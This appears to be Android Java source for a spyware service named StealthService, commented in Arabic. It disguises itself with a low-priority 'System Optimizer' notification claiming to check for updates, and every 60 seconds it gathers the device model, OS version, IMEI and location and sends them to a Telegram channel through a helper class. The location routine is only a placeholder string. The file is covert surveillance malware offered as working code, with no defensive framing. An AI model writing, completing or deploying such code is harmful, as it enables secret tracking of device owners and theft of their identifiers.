package com.metasploit.hider;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.location.Location;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.telephony.TelephonyManager;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class StealthService extends Service {

    private static final String TAG = "StealthService";
    private static final String CHANNEL_ID = "SystemUpdate";
    private Handler handler = new Handler(Looper.getMainLooper());
    
    // تكرار الإرسال كل 60 ثانية
    private static final long INTERVAL_MS = 60000; 

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
        startForeground(1, createNotification());
        
        // البدء في حلقة جمع البيانات
        schedulePeriodicWork();
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(CHANNEL_ID, "System Sync", NotificationManager.IMPORTANCE_MIN);
            channel.setDescription("Running in background for optimization");
            getSystemService(NotificationManager.class).createNotificationChannel(channel);
        }
    }

    private Notification createNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("System Optimizer")
                .setContentText("Checking for updates...")
                .setSmallIcon(R.drawable.ic_stat_name) // تأكد من وجود أيقونة صغيرة
                .setPriority(NotificationCompat.PRIORITY_LOW)
                .build();
    }

    private void schedulePeriodicWork() {
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                collectAndSendCurrentState();
                handler.postDelayed(this, INTERVAL_MS);
            }
        }, INTERVAL_MS);
    }

    private void collectAndSendCurrentState() {
        StringBuilder payload = new StringBuilder();
        
        // معلومات الجهاز
        payload.append("[DEVICE INFO]\n");
        payload.append("Model: ").append(Build.MODEL).append("\n");
        payload.append("OS: ").append(Build.VERSION.RELEASE).append("\n");
        payload.append("IMEI: ").append(getImei()).append("\n");
        
        // الموقع
        payload.append("\n[LOCATION]\n");
        payload.append(getLastKnownLocation());

        TelegramSender.sendMessage(payload.toString());
        Log.d(TAG, "Payload sent to Telegram");
    }

    private String getImei() {
        try {
            TelephonyManager tm = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
            if (tm != null) {
                return tm.getImei(); // يتطلب إذن READ_PHONE_STATE في أندرويد أحدث
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        return "N/A";
    }

    private String getLastKnownLocation() {
        // يمكن تحسين هذا الجزء باستخدام LocationManager الحقيقي
        return "Lat/Lng calculated via GPS provider"; 
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        handler.removeCallbacksAndMessages(null);
    }
                                          }
